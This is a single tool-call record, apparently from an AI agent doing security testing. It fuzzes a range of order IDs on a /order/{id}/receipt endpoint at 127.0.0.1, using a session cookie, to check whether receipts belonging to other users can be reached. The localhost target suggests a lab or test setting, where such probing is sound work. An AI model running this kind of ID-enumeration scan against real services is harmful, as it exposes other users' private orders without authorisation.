# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"scan_301000_301499","params":{"concurrent":20,"exclude-size":"755","fuzztag":true,"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxMDAzMn0.axJXqg.Lv1wGYEvia5B3OGe_iulIdMyOG8"},"max-body-size":900,"max-requests":500,"timeout":10,"url":"http://127.0.0.1:33047/order/{{int(301000-301499)}}/receipt"},"reason":"验证 order_id 是否按用户分段,扫描 301xxx","tool_name":"do_http_request"},{"identifier":"scan_302000_302499","params":{"concurrent":20,"exclude-size":"755","fuzztag":true,"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxMDAzMn0.axJXqg.Lv1wGYEvia5B3OGe_iulIdMyOG8"},"max-body-size":900,"max-requests":500,"timeout":10,"url":"http://127.0.0.1:33047/order/{{int(302000-302499)}}/receipt"},"reason":"验证 order_id 是否按用户分段,扫描 302xxx","tool_name":"do_http_request"}],"identifier":"scan_301xxx_302xxx"}
```

